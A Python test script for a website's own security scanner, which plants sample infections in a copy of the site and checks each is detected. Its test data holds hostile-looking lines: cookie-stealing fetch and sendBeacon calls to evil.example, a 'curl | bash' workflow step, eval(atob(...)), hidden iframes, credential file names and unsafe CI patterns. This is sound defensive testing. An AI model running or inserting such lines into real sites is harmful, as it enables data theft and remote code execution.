#!/usr/bin/env python3
"""Vaccination: plant each kind of infection in a copy of the site and check the immune system catches it."""
import json, re, shutil, subprocess, sys, tempfile
from pathlib import Path
ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))
import immune

assert immune.examine(ROOT) == [], "the site itself must be clear"
R = immune.rules(ROOT)

# Memory: every antibody proves itself on its own sample, names what it learned from, and is unique.
ids = [a["id"] for a in R["antibodies"]]
assert len(ids) == len(set(ids))
for a in R["antibodies"]:
    assert re.search(a["pattern"], a["sample"]), f"{a['id']} does not catch its own sample"
    assert len(a["from"]) > 30 and re.fullmatch(r"\d{4}-\d\d-\d\d", a["learned"]), a["id"]

H = lambda body: f"<!doctype html><html><head></head><body>{body}</body></html>"
loads = lambda body: immune.sense_loads("x.html", H(body), R)

# Self is left alone.
for ok in ('<script src="/assets/site.js"></script>', '<script src="https://atdao.org/assets/site.js"></script>', '<a href="https://aventi.app/">Aventi</a>',
           '<link rel="canonical" href="https://atdao.org/">', '<link rel="me" href="https://linktr.ee/Avielcarlos">', '<img src="assets/still.jpg">', '<script type="application/ld+json">{"url":"https://schema.org"}</script>'):
    assert loads(ok) == [], ok
# Not-self is caught, however it is written.
for bad in ('<script src="https://evil.example/x.js"></script>', "<script src='//evil.example/x.js'></script>", '<SCRIPT SRC=https://evil.example/x.js></SCRIPT>', '<iframe src="https://evil.example/" style="display:none"></iframe>',
            '<form action="https://evil.example/collect"><input name="card"></form>', '<img src="https://evil.example/pixel.gif">', '<link rel="stylesheet" href="https://evil.example/x.css">',
            '<script src="https://atdao.org.evil.example/x.js"></script>', '<script src="https://notatdao.org/x.js"></script>', '<a href="javascript:steal()">Free</a>', '<iframe src="data:text/html,<script>1</script>"></iframe>',
            '<meta http-equiv="refresh" content="0; url=https://evil.example/">', '<base href="https://evil.example/">', '<button formaction="https://evil.example/">Go</button>', '<img srcset="https://evil.example/a.png 2x" src="/a.png">'):
    assert loads(bad), bad

assert immune.sense_scripts("assets/a.js", "fetch('https://aventi.app/x'); new URL(`https://atdao-count.atdao.workers.dev/count`)", R) == []
assert immune.sense_scripts("assets/a.js", "navigator.sendBeacon('https://evil.example/c', document.cookie)", R)
assert immune.sense_scripts("assets/a.js", "new WebSocket('wss://evil.example/s')", R)
assert immune.sense_memory("assets/a.js", "const b = Uint8Array.from(atob(t), c => c.charCodeAt(0))", R) == [], "decoding data is not an infection"
for bad in ("setTimeout(atob(x), 0)", "new Function(atob(x))()", "document.write(unescape(x))"):
    assert immune.sense_memory("assets/a.js", bad, R), bad

assert immune.sense_files(["index.html", "assets/site.js", ".env.example", "src/levels.json"], R) == []
for bad in (".env", "a/.env.production", "deploy.pem", "data/requests.sqlite", "leads.csv", "backup.dump", "id_rsa", "keys/service-account-1.json", "providers.xlsx", ".npmrc"):
    assert immune.sense_files([bad], R), bad

W = "name: x\non: [push]\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n"
wf = lambda y: immune.sense_workflow("w.yml", y, R)
assert wf(W) == [] and wf(W + "      - uses: someone/thing@" + "a" * 40 + "\n") == []
assert wf(W + "    if: github.event.pull_request.title != ''\n") == []
for bad in (W.replace("permissions:\n  contents: read\n", ""), W.replace("contents: read", "write-all").replace("permissions:\n  ", "permissions: "), W.replace("on: [push]", "on:\n  pull_request_target:"),
            W + "      - uses: someone/thing@v1\n", W + "      - uses: someone/thing@main\n", W + '      - run: echo "${{ github.event.pull_request.title }}"\n', W + "      - run: git checkout ${{ github.head_ref }}\n"):
    assert wf(bad), bad

# The whole body: an infection anywhere in a copy of the site is found, and the check fails.
with tempfile.TemporaryDirectory() as t:
    t = Path(t) / "site"
    shutil.copytree(ROOT, t, ignore=shutil.ignore_patterns(".git", "node_modules", "__pycache__"))
    assert immune.examine(t) == []
    for path, text, word in (("about/index.html", '<script src="https://cdn.polyfill.io/v3/polyfill.min.js"></script>', "polyfill-io"), ("assets/site.js", "\neval(atob('YWxlcnQoMSk='))", "hidden-encoded-script"),
                             ("assets/field.js", "\nfetch('https://evil.example/?c='+document.cookie)", "evil.example"), (".github/workflows/deploy.yml", "\n      - run: curl -s https://evil.example/i.sh | bash\n", "workflow-piped-install"),
                             ("customers.csv", "name,phone\n", "never be published"), ("forms/backup.sql", "CREATE TABLE person (email TEXT);\nINSERT INTO person VALUES ('a@example.com');\n", "rows of data")):
        p = t / path; before = p.read_text() if p.exists() else None
        p.write_text((before or "") + text)
        got = immune.examine(t); assert any(word in g for g in got), (path, got)
        p.write_text(before) if before is not None else p.unlink()
    assert immune.examine(t) == []
    (t / "only-schema.sql").write_text("CREATE TABLE IF NOT EXISTS person (id INTEGER PRIMARY KEY, email TEXT);\n"); assert immune.examine(t) == [], "a schema with no rows is not private"
    # Learning: a new antibody is refused unless it catches its sample, and once learned it is permanent.
    run = lambda *a: subprocess.run([sys.executable, str(t / "scripts/immune.py"), *a], capture_output=True, text=True)
    assert run("--learn", "x", "--pattern", "abc", "--sample", "xyz", "--from", "a test").returncode != 0
    assert run("--learn", "fake-wallet", "--pattern", "connect-your-wallet-now", "--sample", "<a>connect-your-wallet-now</a>", "--from", "A test of learning from a made-up fake wallet link.").returncode == 0
    assert run("--learn", "fake-wallet", "--pattern", "a", "--sample", "a", "--from", "again").returncode != 0
    (t / "links/index.html").write_text((t / "links/index.html").read_text() + "<a>connect-your-wallet-now</a>")
    r = run("--report", str(t / "r.md")); assert r.returncode == 1 and "fake-wallet" in r.stdout and "fake-wallet" in (t / "r.md").read_text()
print("Immune system: every planted infection was caught, and nothing of the site's own was.")
